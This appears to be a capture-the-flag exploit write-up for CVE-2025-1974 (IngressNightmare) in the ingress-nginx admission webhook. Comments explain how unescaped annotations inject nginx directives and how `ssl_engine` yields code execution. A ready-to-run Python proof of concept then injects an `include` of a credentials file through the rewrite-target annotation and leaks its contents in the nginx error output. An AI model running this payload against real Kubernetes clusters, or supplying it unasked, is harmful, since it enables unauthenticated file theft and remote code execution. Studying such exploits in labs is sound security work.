# CVE-2025-1974 (IngressNightmare) - ingress-nginx admission webhook
# Target: https://host.docker.internal:10443  (unauthenticated)
# Discovery: TLS cert SAN = ingress-nginx-controller-admission.ingress-nginx.svc
#   POST an AdmissionReview to /networking/v1/ingresses -> 200 {"response":{"allowed":true}}
#   (path-agnostic; non-POST -> 400 empty, non-Ingress kind -> 500)
#
# The webhook renders the submitted Ingress into an nginx config and runs `nginx -t`,
# returning raw nginx stderr. Certain annotations are injected verbatim into the
# generated config without escaping (snippet annotations are disabled):
#   - nginx.ingress.kubernetes.io/auth-tls-secret   (server/main ctx, newline escape)
#   - nginx.ingress.kubernetes.io/rewrite-target    (location ctx, newline escape)
#
# PoC payload (auth-tls-secret) escapes to main ctx and injects arbitrary directives;
# e.g. `ssl_engine /path.so` reaches OpenSSL dlopen() = the RCE primitive.
#
# File-read PoC (location ctx) -> raw file content leaks in the nginx error:
#   annotation rewrite-target = "/;\ninclude /etc/nginx/credentials/flag.b64;\n#"
#   -> [emerg] unknown directive "<redacted-base64>" in /etc/nginx/credentials/flag.b64:1
#   base64 -d => flag{<redacted>}

python3 - <<'PY'
import json,ssl,urllib.request
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
URL="https://host.docker.internal:10443/networking/v1/ingresses"
spec={"rules":[{"host":"t.example.com","http":{"paths":[{"path":"/","pathType":"Prefix","backend":{"service":{"name":"s","port":{"number":80}}}}]}}]}
ar={"apiVersion":"admission.k8s.io/v1","kind":"AdmissionReview","request":{"uid":"u","kind":{"group":"networking.k8s.io","version":"v1","kind":"Ingress"},"resource":{"group":"networking.k8s.io","version":"v1","resource":"ingresses"},"operation":"CREATE","userInfo":{"username":"a"},"object":{"apiVersion":"networking.k8s.io/v1","kind":"Ingress","metadata":{"name":"t","namespace":"default","annotations":{"nginx.ingress.kubernetes.io/rewrite-target":"/;\ninclude /etc/nginx/credentials/flag.b64;\n#"}},"spec":spec}}}
req=urllib.request.Request(URL,data=json.dumps(ar).encode(),headers={"Content-Type":"application/json"})
print(urllib.request.urlopen(req,context=ctx,timeout=12).read().decode())
PY
